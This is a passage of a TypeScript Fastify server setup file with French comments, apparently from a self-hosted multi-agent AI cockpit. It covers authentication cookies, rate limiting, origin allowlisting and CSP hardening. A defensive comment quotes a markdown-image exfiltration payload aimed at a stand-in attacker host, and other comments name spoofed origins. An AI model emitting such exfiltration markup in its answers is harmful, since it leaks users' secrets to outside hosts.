// Construction de l'instance Fastify : registers, hooks, routes, helpers.
// Fonction `buildApp` pure (pas de listen, pas de side-effect global au top-level
// du process). Permet le test direct via `app.inject()` sans réseau.
// Le bootstrap (token, reconciliation, MCP, web-push, signal handlers, listen)
// est dans `index.ts`.
import { existsSync, realpathSync, statSync } from "node:fs";
import { basename, isAbsolute, resolve, sep } from "node:path";
import { createHash } from "node:crypto";
import Fastify, {
  type FastifyInstance,
  type FastifyRequest,
} from "fastify";
import websocket from "@fastify/websocket";
import fastifyStatic from "@fastify/static";
import cookie from "@fastify/cookie";
import type { WebSocket } from "ws";

import {
  completeClientCommand,
  conversationsForProject,
  createAuthSession,
  createConversation,
  createPatchProposal,
  createProject,
  decidePatchProposal,
  db,
  decideWorkOrder,
  getAuthSession,
  getConversation,
  getPatchProposal,
  getProject,
  getProjectBySlug,
  getSetting,
  getWorkOrder,
  latestConversationWorkOrder,
  auditSid,
  insertAuditEvent,
  isAuthSessionActive,
  insertMessage,
  insertProjectWorkOrder,
  listActiveAuthSessions,
  listAuditEventsPage,
  listConversationsByScope,
  setConversationArchived,
  setProjectArchived,
  listMessages,
  findSentRequest,
  listPatchProposals,
  listProjectWorkOrders,
  listProjects,
  reserveClientCommand,
  revokeAllAuthSessions,
  revokeAuthSession,
  setContextPath,
  setSetting,
  updateConversation,
  updateProject,
  DB_PATH,
} from "./db.ts";
import {
  ensureRepoExists,
  getRepoDiff,
  getRepoHead,
  nextAvailableSlug,
  PathTraversalError,
  PROJECTS_ROOT,
  SLUG_REGEX,
  SlugError,
  slugify,
  validateSlug,
} from "./projects/workspace.ts";
import { ALLOWLIST_KEYS, runProjectCommand } from "./projects/commands.ts";
import { registerEvalRoutes } from "./routes/eval.ts";
import { registerClassroomRoutes } from "./routes/classroom.ts";
import { registerTerminalRoutes } from "./routes/terminal.ts";
import { registerMcpGatewayRoutes } from "./mcp/gateway/routes.ts";
import { registerToolsV2Routes } from "./mcp/gateway/routes_v2.ts";
import { bootstrapToolsRegistry } from "./mcp/gateway/bootstrap.ts";
import { registerMcpExternalRoutes } from "./mcp/external/routes.ts";
import { registerMcpMarketplaceRoutes } from "./mcp/marketplace/routes.ts";
import { registerMediaRoutes } from "./media/routes.ts";
import { registerConversationDataRoutes } from "./conversation_data.ts";
import { registerChatMediaRoutes } from "./media/chat_media.ts";
import { derivesFromAttachment, MAX_PENDING_FILES, registerConversationFileRoutes, SITE_PREVIEW_CSP } from "./conversation_files.ts";
import { bootstrapMediaModels } from "./media/bootstrap.ts";
import { registerIntegrationsRoutes } from "./integrations/routes.ts";
import { bootstrapIntegrationsTools } from "./integrations/bootstrap.ts";
import { registerOAuthRoutes } from "./oauth/routes.ts";
import {
  isBobyContextEnabled,
  setBobyContextEnabled,
  getVerbosity,
  setVerbosity,
  getBobyContextMeta,
  reloadBobyContext,
} from "./prompts/boby_context.ts";
import { isCyberModeEnabled, setCyberModeEnabled } from "./prompts/cyber_context.ts";
import { isPerfModeEnabled, setPerfModeEnabled } from "./connectors/perf_mode.ts";
import { registerWorkflowsRoutes } from "./workflows/routes.ts";
import { registerAgenticRoutes } from "./agentic/routes.ts";
import { addLiveEmit } from "./live.ts";
import { bureauActions, bureauTasks, noteBureauAction } from "./bureau_actions.ts";
import { registerGuardRoutes } from "./guard/routes.ts";
import { registerMessageSearchRoutes } from "./message_search.ts";
import { registerFeatureSettingsRoutes } from "./features/routes.ts";
import { hasModel } from "./connectors/model_catalog.ts";
import { registerEngineRoutes } from "./engine/routes.ts";
import { isEngineEnabled } from "./engine/config.ts";
import { normalizeApprovalDecision } from "./approval_decision.ts";
import { registerProjectEditorRoutes } from "./editor/project_routes.ts";
import { registerEditorRoutes } from "./editor/routes.ts";
import { registerCouncilRoutes } from "./council/routes.ts";
import { registerMarketplaceRoutes } from "./connectors_marketplace/routes.ts";
import { ProjectBuildCoordinator } from "./projects/builds.ts";
import { registerProjectBuildRoutes, STATIC_PREVIEW_CSP } from "./projects/build_routes.ts";
import { registerProjectLifecycleRoutes } from "./projects/routes.ts";
import { registerAutonomyRoutes } from "./autonomy/routes.ts";
import { quarantineJobDecision, quarantineOrphanWorktree } from "./jobs/worktree.ts";
import { getJob } from "./jobs/store.ts";
import { startAutonomyDaemon } from "./autonomy/daemon.ts";
import { registerRoutinesRoutes } from "./routines/routes.ts";
import { startRoutinesScheduler } from "./routines/scheduler.ts";
import { registerQuestionsRoutes } from "./questions/routes.ts";
import { registerDayRoutes } from "./day/routes.ts";
import { registerTakeoverRoutes } from "./takeovers/routes.ts";
import { registerAssistantRoutes } from "./assistants/routes.ts";
import { registerBrokerRoutes } from "./broker/routes.ts";
import { registerToolsCatalogRoutes } from "./tools_catalog/routes.ts";
import { registerPacksRoutes } from "./packs/routes.ts";
import { configureQuestionsRuntime, type ResumeTurnInput } from "./questions/store.ts";
import { buildResumeCommand } from "./questions/resume.ts";
import { notifyQuestion } from "./telegram/notify.ts";
import { registerMemoryV2Routes } from "./routes/memory_v2.ts";
import { registerUserMemoryRoutes } from "./user_memory.ts";
import { registerSitePublishRoutes } from "./site_publish.ts";
import { registerMissionRoutes } from "./mission/routes.ts";
import { registerSkillsRoutes } from "./routes/skills.ts";
import { installBundledSkills } from "./skills/bundled.ts";
import { rescanSkills } from "./skills/scan.ts";
import { registerUsageRoutes } from "./routes/usage.ts";
import { auditWorkOrderPolicy } from "./policy/workorder_audit.ts";
import { registerCodexConnectionRoutes } from "./connectors/codex_connection_routes.ts";
import { registerIaRoutes } from "./ia_routes.ts";
import { registerCliHooksRoutes } from "./cli_hooks/routes.ts";
import { applyPatchProposal, PatchApplyError } from "./projects/apply.ts";
import { reviewPatchWithCouncil } from "./projects/review.ts";
import { getSandboxStatus, WriteRefusedError } from "./projects/guards.ts";
import { CouncilAlreadyInFlightError } from "./jobs/council-runner.ts";
import {
  activateMemoryItem,
  archiveMemoryItem,
  createMemoryItem,
  getMemoryItem,
  listMemoryItems,
  MEMORY_KINDS,
  MEMORY_SOURCE_TYPES,
  MEMORY_STATUSES,
  MemoryValidationError,
  memoryStatus,
  searchMemoryItems,
  supersedeMemoryItem,
} from "./memory/items.ts";
import { getMemoryContextForProject } from "./memory/inject.ts";
import {
  getAuthTokenAgeDays,
  isAuthTokenExpired,
  rotateAuthToken,
  TOKEN_MAX_AGE_DAYS,
  verifyAuthToken,
} from "./auth.ts";
import { createLoginFailureTracker } from "./safety/auth_guards.ts";
import { patchConversation } from "./handlers/conversations.ts";
import { log } from "./logger.ts";
import {
  AUDIT_LIMITE_DEFAUT,
  AUDIT_LIMITE_MAX,
  projeterEvenementAudit,
} from "./audit_view.ts";
import {
  allConnectorInfo,
  clearCooldown,
  connectorInfo,
  getConnector,
  listConnectors,
  probeAllConnectorInfo,
  probeConnectorInference,
  setKilled,
  isKilled,
} from "./connectors/registry.ts";
import { answerApprovedWorkflow, messagesToHistoryTurns, runTurn } from "./orchestrator.ts";
import { summarizeTurns, windowForMode } from "./council/history_window.ts";

/** Modes dont le plafond de contexte est exposé à l'UI (#48). */
const MODES_CONTEXTE = ["direct", "group", "debate", "discussion", "boss", "agentique", "projet", "boby"] as const;
import { generateWorkOrder, validateWorkOrder } from "./workorder.ts";
import { registerPushRoutes } from "./push/routes.ts";
import { registerMCPRoutes } from "./mcp/routes.ts";
import {
  addAllowedRoot,
  motifRefusConfinement,
  allowedRoots,
  autoVerifyEnabled,
  hostWorktreeAvailable,
  hostWorktreeEnabled,
  setHostWorktree,
  cancelExecution,
  decideSandboxRun,
  getSandboxState,
  getActiveRunCount,
  isPathAllowed,
  removeAllowedRoot,
  setAutoVerify,
  startExecution,
} from "./executor.ts";
import { cliAvailable } from "./connectors/process.ts";
import { buildRevision } from "./build_revision.ts";
import { variantTitle } from "./conversation_title.ts";
import { MAX_MESSAGE_CHARS } from "./limits.ts";
import { degradationSnapshot, isDegraded } from "./health/degradation.ts";
import type {
  ClientCommand,
  SendCommand,
  ServerEvent,
  StopCommand,
} from "./protocol.ts";

// --- Constantes -----------------------------------------------------------
// Endpoints REST publics : login (forcément avant d'avoir une session),
// whoami (pour que l'UI sache si elle doit afficher l'écran de login),
// et health liveness minimal.
const PUBLIC_PATHS = new Set([
  "/api/auth/login",
  // Logout public : le handler révoque si session valide ET clear le cookie
  // dans tous les cas. Si logout exigeait une session, un cookie fantôme
  // (session déjà morte / clear raté) restait indéfiniment — login « cassé ».
  "/api/auth/logout",
  "/api/auth/whoami",
  "/api/health",
  "/api/version",
]);

// PR-CLEANUP v0.89.2 : version affichée via /health racine.
// Source: tag git le plus récent au boot, fallback "dev".
const BOBY_VERSION = process.env.BOBY_VERSION || "0.92.0";

function parsePageInteger(value: unknown, fallback: number): number {
  if (value === undefined) return fallback;
  return typeof value === "string" && /^\d+$/.test(value) ? Number(value) : NaN;
}

const SESSION_TTL = 12 * 3600;
const SESSION_COOKIE = "hermes_session";

/**
 * Cookie de session : Secure par DÉFAUT en prod (ne doit jamais transiter
 * sur un hop HTTP — myboby.org est exposé via Cloudflare Tunnel).
 * `COUNCIL_COOKIE_SECURE=false` réservé au dev local en HTTP ; `=true` le
 * force aussi en dev derrière un TLS (Tailscale cert). Audit 2026-06-15 (F9).
 *
 * setCookie et clearCookie DOIVENT partager les mêmes attributs (path /
 * httpOnly / sameSite / secure), sinon le navigateur ignore le clear et le
 * cookie fantôme reste — login "impossible" après un logout incomplet.
 */
function sessionCookieSecure(): boolean {
  const flag = (process.env.COUNCIL_COOKIE_SECURE ?? "").toLowerCase();
  return (
    flag === "true" ||
    (process.env.NODE_ENV === "production" && flag !== "false")
  );
}

function sessionCookieBaseOpts(): {
  httpOnly: true;
  sameSite: "strict";
  path: "/";
  secure: boolean;
} {
  return {
    httpOnly: true,
    sameSite: "strict",
    path: "/",
    secure: sessionCookieSecure(),
  };
}

/**
 * Période du ping WebSocket. Doit rester nettement sous le délai d'inactivité
 * du proxy le plus strict devant boby (tunnel Cloudflare / Funnel Tailscale,
 * de l'ordre de la centaine de secondes).
 */
const WS_PING_INTERVAL_MS = 25_000;
/** Période de revérification des sessions des sockets ouvertes (rotation hors processus). */
const WS_SESSION_CHECK_MS = 2_000;

export interface UiPrefs {
  showThinking: boolean;
  shareThinking: boolean;
}

/**
 * Préférences d'affichage persistées serveur (P1 #23). Défaut : tout activé,
 * pour ne rien changer au comportement observé jusqu'ici.
 */
export function readUiPrefs(): UiPrefs {
  const raw = getSetting("ui.prefs");
  if (!raw) return { showThinking: true, shareThinking: true };
  try {
    const d = JSON.parse(raw) as Partial<UiPrefs>;
    return {
      showThinking: typeof d.showThinking === "boolean" ? d.showThinking : true,
      shareThinking: typeof d.shareThinking === "boolean" ? d.shareThinking : true,
    };
  } catch {
    return { showThinking: true, shareThinking: true };
  }
}

const CURRENCIES = new Set(Intl.supportedValuesOf("currency")); // ISO 4217 de l'ICU : « ABC », « XXX » refusés

/** Utilisateur de la devise d'affichage : en-tête x-boby-user (comme workflows/day/engine), "bibi" par défaut, null si invalide. */
function currencyUser(req: FastifyRequest): string | null {
  const h = req.headers["x-boby-user"];
  if (h === undefined) return "bibi";
  return typeof h === "string" && /^[\w.-]{1,64}$/.test(h) ? h : null;
}

/** Devise d'affichage choisie (code ISO à trois lettres) ; null : devise du fournisseur, sans conversion. */
function readCurrencyPref(user: string | null): string | null {
  const v = user ? getSetting(`ui.currency.${user}`) : null;
  return v && CURRENCIES.has(v) ? v : null;
}

/** Exécutants acceptés pour un ordre de travail (borne le brouillon persisté). */
const WORK_ORDER_EXECUTORS = ["claude-code", "codex"];

export interface WorkOrderDraft {
  projectPath: string;
  executor: string;
}

/**
 * Brouillon de cible des ordres de travail (P0 #10a).
 * Tolérant à une valeur absente ou corrompue : on retombe sur un brouillon
 * vide plutôt que de faire échouer GET /api/settings.
 */
export function readWorkOrderDraft(): WorkOrderDraft {
  const raw = getSetting("workorder.draft");
  if (!raw) return { projectPath: "", executor: "claude-code" };
  try {
    const d = JSON.parse(raw) as Partial<WorkOrderDraft>;
    return {
      projectPath: typeof d.projectPath === "string" ? d.projectPath : "",
      executor: WORK_ORDER_EXECUTORS.includes(String(d.executor))
        ? String(d.executor)
        : "claude-code",
    };
  } catch {
    return { projectPath: "", executor: "claude-code" };
  }
}

const RATE_WINDOW_MS = 60_000;
const RATE_MAX_AUTHED = 240;
/** Lectures (GET) d'une session authentifiée : un cockpit en émet ~40 par écran, un usage humain ne doit jamais s'y heurter. */
const RATE_MAX_READ = 6000;
const RATE_MAX_LOGIN = 8;
// Rate-limit WS : K tours/min par session pour éviter qu'un script abuse
// (audit Codex v0.2.0).
const WS_RATE_MAX = 30;

// Brief 2 v0.92.0 — mode "boss" (chef + auditeurs + synthèse).
const MODES = new Set(["direct", "group", "debate", "discussion", "boss", "agentique", "projet", "boby"]);
const MAX_TEXT = MAX_MESSAGE_CHARS;
const MAX_PARTICIPANTS = 12;

// --- Helpers purs ---------------------------------------------------------
// NB : l'état du rate-limit (rateBuckets) est désormais une closure de
// buildApp() — audit Antigravity P1 #1 — afin qu'aucune instance ne
// puisse polluer une autre (tests / dev / prod) dans le même process.
function isAuthed(req: FastifyRequest): boolean {
  const sid = req.cookies?.[SESSION_COOKIE];
  if (!sid) return false;
  return getAuthSession(sid, SESSION_TTL) !== null;
}

/**
 * Idempotency-Key — version atomique avec réservation avant effet de bord
 * (audit Codex v0.2.0). Scopée par route + session + body canoniques.
 * Deux requêtes concurrentes avec la même clé : une seule passe, l'autre
 * reçoit 425 (in-flight) ou la même réponse une fois complétée.
 */
function canonicalize(v: unknown): unknown {
  if (Array.isArray(v)) return v.map(canonicalize);
  if (v && typeof v === "object") {
    const keys = Object.keys(v as object).sort();
    const out: Record<string, unknown> = {};
    for (const k of keys) out[k] = canonicalize((v as Record<string, unknown>)[k]);
    return out;
  }
  return v;
}
function bodyHashOf(body: unknown): string {
  return createHash("sha256").update(JSON.stringify(canonicalize(body))).digest("hex");
}

async function reserveIdempotency(
  req: FastifyRequest,
  reply: { code: (n: number) => { send: (b: unknown) => unknown } },
): Promise<{ proceed: boolean; key: string }> {
  const raw = req.headers["idempotency-key"];
  const key = Array.isArray(raw) ? raw[0] : raw;
  if (typeof key !== "string" || key.length < 8) {
    reply.code(400).send({
      error: "Header `Idempotency-Key` requis (>=8 caractères) sur cette route.",
    });
    return { proceed: false, key: "" };
  }
  const route = `${req.method} ${req.url.split("?")[0]}`;
  const sessionId = req.cookies?.[SESSION_COOKIE] ?? "anon";
  const r = reserveClientCommand({
    idempotency_key: key,
    body_hash: bodyHashOf(req.body),
    route,
    session_id: sessionId,
  });
  if (r.kind === "conflict") {
    reply.code(409).send({
      error: "Idempotency-Key déjà utilisée avec un body/route/session différents",
    });
    return { proceed: false, key };
  }
  if (r.kind === "in-flight") {
    reply.code(425).send({ error: "Requête identique déjà en cours" });
    return { proceed: false, key };
  }
  if (r.kind === "replay") {
    let parsed: unknown = {};
    try {
      parsed = JSON.parse(r.response);
    } catch {
      /* corruption stockage : on renvoie un objet vide */
    }
    reply.code(r.statusCode || 200).send(parsed);
    return { proceed: false, key };
  }
  return { proceed: true, key };
}

function completeIdempotency(key: string, response: unknown, statusCode = 200): void {
  if (!key) return;
  completeClientCommand(key, statusCode, JSON.stringify(response));
}

/** Valide et normalise une commande `send` reçue sur la WebSocket. */
function parseSendCommand(raw: unknown): SendCommand | string {
  if (typeof raw !== "object" || raw === null) return "commande illisible";
  const c = raw as Record<string, unknown>;
  if (c.type !== "send") return "type de commande inconnu";
  if (typeof c.conversationId !== "string" || !c.conversationId) return "conversationId manquant";
  if (typeof c.mode !== "string" || !MODES.has(c.mode)) return "mode invalide";
  if (c.clientRequestId !== undefined && (typeof c.clientRequestId !== "string" || !/^[a-zA-Z0-9._-]{1,64}$/.test(c.clientRequestId))) return "clientRequestId invalide";
  if (typeof c.text !== "string" || c.text.trim() === "") return "message vide";
  if (c.text.length > MAX_TEXT) return `message trop long (max ${MAX_TEXT})`;
  if (!Array.isArray(c.participantIds)) return "participantIds invalide";
  const ids = [...new Set(c.participantIds.filter((x): x is string => typeof x === "string"))];
  if (ids.length === 0) return "aucun participant";
  if (ids.length > MAX_PARTICIPANTS) return `trop de participants (max ${MAX_PARTICIPANTS})`;
  let maxRounds: number | undefined;
  if (c.maxRounds !== undefined) {
    if (typeof c.maxRounds !== "number" || !Number.isInteger(c.maxRounds)) return "maxRounds doit être un entier";
    maxRounds = Math.max(1, Math.min(c.maxRounds, 10));
  }
  const shareThinking = typeof c.shareThinking === "boolean" ? c.shareThinking : undefined;
  if (
    c.expectedProjectId !== undefined &&
    c.expectedProjectId !== null &&
    (typeof c.expectedProjectId !== "string" || c.expectedProjectId.length === 0)
  ) {
    return "expectedProjectId invalide";
  }
  if (
    c.fileIds !== undefined &&
    (!Array.isArray(c.fileIds) || c.fileIds.length > MAX_PENDING_FILES || !c.fileIds.every((x) => typeof x === "string"))
  ) {
    return "fileIds invalide";
  }
  let models: Record<string, string> | undefined;
  if (c.models !== undefined) {
    if (typeof c.models !== "object" || c.models === null || Array.isArray(c.models)) return "models invalide";
    models = {};
    for (const [id, model] of Object.entries(c.models)) {
      if (typeof model !== "string" || !hasModel(id, model)) return `modèle inconnu pour ${id}`;
      models[id] = model;
    }
  }
  return {
    type: "send",
    conversationId: c.conversationId,
    clientRequestId: c.clientRequestId as string | undefined,
    models,
    mode: c.mode as SendCommand["mode"],
    text: c.text,
    participantIds: ids,
    judgeId: typeof c.judgeId === "string" ? c.judgeId : undefined,
    maxRounds,
    shareThinking,
    expectedProjectId: c.expectedProjectId as string | null | undefined,
    fileIds: c.fileIds as string[] | undefined,
  };
}

/** Valide une commande `stop` reçue sur la WebSocket. */
function parseStopCommand(raw: unknown): StopCommand | string {
  if (typeof raw !== "object" || raw === null) return "commande illisible";
  const c = raw as Record<string, unknown>;
  if (c.type !== "stop") return "type de commande inconnu";
  if (typeof c.conversationId !== "string" || !c.conversationId) return "conversationId manquant";
  return { type: "stop", conversationId: c.conversationId };
}

// AUDIT CODEX : `contextPath` est devenu un `cwd` envoyé à des CLI agents ;
// on valide donc strictement (realpath + dans l'allowlist executor) AVANT
// de persister. Pas de `/`, pas de `$HOME` brut, pas de symlink hors zone.
function validateContextPath(input: string): { ok: true; canonical: string } | { ok: false; error: string } {
  if (typeof input !== "string" || input.trim() === "") {
    return { ok: false, error: "Chemin vide." };
  }
  const trimmed = input.trim();
  if (!trimmed.startsWith("/")) {
    return { ok: false, error: "Chemin doit être absolu (commencer par /)." };
  }
  let canonical: string;
  try {
    canonical = realpathSync.native(trimmed);
  } catch {
    return { ok: false, error: "Chemin introuvable ou symlink cassé." };
  }
  try {
    if (!statSync(canonical).isDirectory()) {
      return { ok: false, error: "Le chemin doit être un dossier." };
    }
  } catch {
    return { ok: false, error: "Chemin inaccessible." };
  }
  // Les projets que Boby crée lui-même (modèles, « Nouveau projet ») vivent sous son dossier de projets :
  // leur première demande n'a pas à attendre qu'on les ajoute aux « Dossiers autorisés ».
  try {
    const managed = realpathSync.native(PROJECTS_ROOT);
    if (canonical.startsWith(managed + sep) && motifRefusConfinement(canonical) === null) return { ok: true, canonical };
  } catch { /* dossier de projets absent : seule la liste autorisée compte */ }
  // Réutilise l'allowlist de l'executor : un chemin doit être ajouté dans
  // « Paramètres → Dossiers autorisés » avant de pouvoir servir de contexte.
  const roots = allowedRoots();
  if (roots.length === 0) {
    return {
      ok: false,
      error: "Aucun dossier autorisé. Ajoute-le dans Paramètres → Dossiers autorisés.",
    };
  }
  const allowed = roots.some((r) => {
    try {
      const rc = realpathSync.native(r);
      return canonical === rc || canonical.startsWith(rc + sep);
    } catch {
      return false;
    }
  });
  if (!allowed) {
    return {
      ok: false,
      error:
        `Hors allowlist (vérification realpath). Ajoute « ${canonical} » dans ` +
        `Paramètres → Dossiers autorisés.`,
    };
  }
  return { ok: true, canonical };
}

// --- buildApp -------------------------------------------------------------
export interface BuildAppOptions {
  /** Port HTTP. Sert à construire ALLOWED_ORIGINS et à exposer dans /api/settings. */
  port?: number;
  /**
   * Lab E2E : n'exécute aucun bootstrap adapter/subprocess.
   * Interdit en NODE_ENV=production (fail-closed).
   */
  labIsolated?: boolean;
  /**
   * Racine statique jetable du laboratoire E2E. Une production ne peut jamais
   * rediriger son bundle par cette option.
   */
  staticRoot?: string;
}

export interface BuiltApp {
  projectBuilds: ProjectBuildCoordinator;
  app: FastifyInstance;
  broadcast: (event: ServerEvent) => void;
  clients: Set<WebSocket>;
  discussionControllers: Map<string, AbortController>;
  buildHash: string;
  port: number;
  /** Nettoyage périodique du rate-limit interne (audit Antigravity P1 #1). */
  pruneRateBuckets: () => void;
}

export async function buildApp(opts: BuildAppOptions = {}): Promise<BuiltApp> {
  if (opts.labIsolated && process.env.NODE_ENV === "production") {
    throw new Error("labIsolated interdit en NODE_ENV=production");
  }
  if (opts.staticRoot !== undefined && (!opts.labIsolated || !isAbsolute(opts.staticRoot))) {
    throw new Error("staticRoot absolu réservé au laboratoire E2E");
  }
  const PORT = opts.port ?? Number(process.env.COUNCIL_PORT || 8787);

  // Audit sécu 2026-06-15 (F8) — le bypass auth /api/eval/* ne doit JAMAIS
  // rester actif en prod : un flag eval oublié ouvre les routes eval sans
  // session. On REFUSE le boot (fail-closed) au lieu d'un simple warn.
  if (process.env.BOBY_EVAL_MODE === "1" && process.env.NODE_ENV === "production") {
    throw new Error(
      "BOBY_EVAL_MODE=1 interdit en production (bypass auth /api/eval/*). " +
        "Retire ce flag avant de démarrer en prod.",
    );
  }

  // Origines autorisées : comparaison EXACTE schéma + hôte + port, sur l'origine
  // canonicalisée. Bloque une page web tierce (ex: evil.com) ouverte dans le
  // navigateur de Bibi qui tenterait de piloter le cockpit authentifié — requête
  // mutante et surtout ouverture de WebSocket cross-origin, que la politique
  // same-origin du navigateur ne bloque pas d'elle-même.
  //
  // Historique du défaut corrigé : la règle précédente ne comparait exactement
  // que dans son premier test, puis retombait sur le seul HOSTNAME — schéma et
  // port ignorés — via des branches loopback / *.ts.net / boby*.local / RFC 1918
  // / ULA IPv6. Mesure du 2026-08-21 (oracle tests/e2e/_audit_ws2.mjs) : 5 des
  // 6 origines usurpées étaient ACCEPTÉES sur /ws, dont http://127.0.0.1:9999,
  // http://192.168.1.66:8080 et https://evil.ts.net (tout tailnet d'autrui).
  // Ces branches ne desservaient AUCUN client légitime : le serveur n'écoute que
  // sur la boucle locale (index.ts, listen host 127.0.0.1) et les deux ingress
  // publics sont des proxies (Cloudflare, Funnel Tailscale). Toute origine
  // légitime supplémentaire passe désormais par BOBY_EXTRA_ORIGINS — le Funnel
  // Tailscale COMPRIS, qui ne tenait qu'à la branche `.ts.net`.
  //
  // Ce que ce contrôle ne fait pas : l'en-tête Origin est déclarative. Elle n'est
  // digne de foi que posée par un navigateur, où aucun JavaScript de page ne peut
  // la modifier ; un client programmatique la forge librement. Ce n'est donc pas
  // une authentification, c'est une barrière anti-CSRF.

  /**
   * Canonicalise une origine : « HTTPS://X:443/ » → « https://x ». Sans ça une
   * valeur Doppler portant un slash final, une majuscule ou le port par défaut
   * explicite ne correspondrait jamais à l'en-tête réellement envoyé.
   *
   * Renvoie null pour une origine inexploitable — donc refusée : chaîne illisible
   * (en-têtes Origin dupliqués que Node a joints par « , », valeur vide), ou
   * schéma non hiérarchique dont `URL.origin` vaut littéralement la chaîne
   * "null" (file://, iframe sandbox).
   */
  function canonicalOrigin(value: string): string | null {
    let canonical: string;
    try {
      canonical = new URL(value).origin;
    } catch {
      return null;
    }
    return canonical === "null" ? null : canonical;
  }

  const ALLOWED_ORIGINS = new Set<string>();
  let entreesIgnorees = 0;
  // Le port de Vite (5173) n'est une origine de confiance qu'en développement
  // explicite (npm run dev pose BOBY_DEV=1) : n'importe quelle page servie là sur
  // le même poste est sinon « du même site » pour le cookie de session.
  for (const raw of [
    ...(process.env.BOBY_DEV === "1" ? [`http://localhost:5173`, `http://127.0.0.1:5173`] : []),
    `http://localhost:${PORT}`,
    `http://127.0.0.1:${PORT}`,
    ...(process.env.BOBY_EXTRA_ORIGINS ?? "").split(","),
  ]) {
    const trimmed = raw.trim();
    if (!trimmed) continue;
    const canonical = canonicalOrigin(trimmed);
    if (canonical === null) {
      // Entrée illisible : ignorée — sens restrictif — plutôt que fatale : une
      // faute de frappe dans Doppler ne doit pas laisser le cockpit hors
      // service. Signalée par sa LONGUEUR, jamais par son contenu : écrire la
      // valeur brute d'une variable d'environnement mal saisie dans un journal
      // append-only, c'est risquer d'y graver un secret collé par erreur — même
      // classe de défaut que les sid en clair d'`audit_events`. Le redactor est
      // à motifs (redact.ts) et ne couvre pas une chaîne quelconque. Le journal
      // `origin.allowlist` ci-dessous dit ce qui a été RETENU : comparer les
      // deux suffit à retrouver l'entrée fautive dans Doppler.
      entreesIgnorees += 1;
      log("error", { msg: "origin.allowlist.entree_illisible", longueur: trimmed.length });
      continue;
    }
    ALLOWED_ORIGINS.add(canonical);
  }
  // Publié à chaque démarrage : c'est la seule façon de VOIR quelles origines
  // sont réellement autorisées après un redémarrage. Une origine légitime
  // absente de Doppler ne se manifeste sinon que par des 403 depuis un
  // téléphone, symptôme muet et pénible à rattacher à sa cause.
  log("event", {
    msg: "origin.allowlist",
    origines: [...ALLOWED_ORIGINS],
    ignorees: entreesIgnorees,
  });

  function originAllowed(origin: string | undefined): boolean {
    // Pas d'en-tête Origin : navigation de premier niveau, chargement d'asset,
    // rappel OAuth, curl, sonde de santé, app.inject des tests. MESURÉ sur un
    // vrai Chromium le 2026-08-21 : un navigateur n'envoie PAS d'Origin sur une
    // navigation ni sur un GET même-origine. Refuser ici répondrait 403 au
    // chargement du cockpit lui-même — ce hook garde AUSSI les fichiers
    // statiques. Le durcissement de ce cas est une décision séparée.
    if (!origin) return true;
    const canonical = canonicalOrigin(origin);
    return canonical !== null && ALLOWED_ORIGINS.has(canonical);
  }

  // --- État rate-limit (closure, audit Antigravity P1 #1) ----------------
  // Map locale à l'instance buildApp() : aucune fuite d'état entre instances
  // (tests, multi-process si jamais on en lance plusieurs).
  const rateBuckets = new Map<string, { count: number; windowStart: number }>();

  // AH3 (audit auth v0.4) : tracker bruteforce auth, scopé closure (idem).
  // Le rate-limit générique au-dessus compte chaque tentative ; ce tracker-ci
  // ne compte que les ÉCHECS et applique un lockout dur de 5min après 5
  // échecs en 60s.
  const loginFailures = createLoginFailureTracker();
  function checkRate(key: string, limit: number): boolean {
    const t = Date.now();
    const b = rateBuckets.get(key);
    if (!b || t - b.windowStart > RATE_WINDOW_MS) {
      rateBuckets.set(key, { count: 1, windowStart: t });
      return true;
    }
    b.count++;
    return b.count <= limit;
  }
  function pruneRateBuckets(): void {
    const t = Date.now();
    for (const [k, b] of rateBuckets) {
      if (t - b.windowStart > 2 * RATE_WINDOW_MS) rateBuckets.delete(k);
    }
  }

  // trustProxy limité à la loopback : les deux ingress publics (cloudflared pour
  // myboby.org, tailscaled pour le Funnel) terminent sur 127.0.0.1. Sans ça tout
  // le trafic Internet arrive avec req.ip = 127.0.0.1 — un seul bucket partagé,
  // donc le lockout login de n'importe quel visiteur bloque aussi Bibi, et les
  // sessions/audits n'attribuent plus rien. On ne fait confiance QU'à la
  // loopback : la valeur retenue est celle ajoutée par le proxy local, pas un
  // X-Forwarded-For que le client aurait forgé.
  const app = Fastify({
    logger: false,
    bodyLimit: 1_000_000,
    trustProxy: ["127.0.0.1", "::1"],
  });
  await app.register(cookie);
  await app.register(websocket);

  // Hardening 28-mai H6 — Security headers sur TOUTES les réponses HTTP.
  // CSP strict : self only, pas d'inline JS, pas d'eval, pas de framing.
  // HSTS : 1 an avec preload-ready (déploiement myboby.org via Cloudflare TLS).
  // X-Frame-Options : DENY (no clickjacking).
  // X-Content-Type-Options : nosniff (no MIME confusion).
  // Referrer-Policy : same-origin (no leak vers external).
  // Permissions-Policy : disable les APIs sensibles non utilisées.
  // Cross-Origin-Opener-Policy / Resource-Policy : same-origin (audit myboby.org 13-juin —
  // isolation du contexte de navigation + empêche le chargement cross-origin des ressources ;
  // COEP volontairement ABSENT car require-corp casserait les sous-ressources cross-origin).
  app.addHook("onSend", async (_req, reply, payload) => {
    // Durcissement CSP (audit myboby.org 13-juin) :
    // - script-src : 'unsafe-inline' REMPLACÉ par le hash du SEUL <script> inline (kill-switch SW
    //   de dist/web/index.html). Le bundle applicatif est externe (src=/assets/*.js → couvert par
    //   'self'), donc retirer 'unsafe-inline' ne casse PAS l'app ; au pire un hash périmé bloque
    //   juste le kill-switch (l'app se charge quand même). Si index.html est rebuildé et que ce
    //   script change, recalculer : sha256(contenu entre <script>…</script>) base64.
    // - connect-src : 'https:' large RETIRÉ (le front ne fait que du fetch self + WebSocket
    //   same-origin) → réduit le canal d'exfil en cas de XSS.
    // - img-src : 'https:' large RETIRÉ pour la même raison (audit 2026-08-21). Un message
    //   assistant contenant ![](https://attaquant/?x=secret) est rendu en <img> par
    //   ChatThread.tsx (react-markdown, aucun override `img`, aucune sanitization) et la
    //   requête sortante exfiltre. Vérifié avant retrait : le front ne charge AUCUNE image
    //   distante (les 41 icon_url du catalogue sont des emoji, icônes/manifest/médias
    //   sont en 'self'). 'data:' et 'blob:' conservés : ils n'émettent aucune requête.
    // - style-src 'unsafe-inline' CONSERVÉ volontairement (le retirer casserait les styles inline).
    const sitePreview = (_req.routeOptions.config as { bobySitePreview?: boolean }).bobySitePreview === true;
    const staticPreview = sitePreview || (_req.routeOptions.config as { bobyStaticPreview?: boolean }).bobyStaticPreview === true;
    reply.header(
      "Content-Security-Policy",
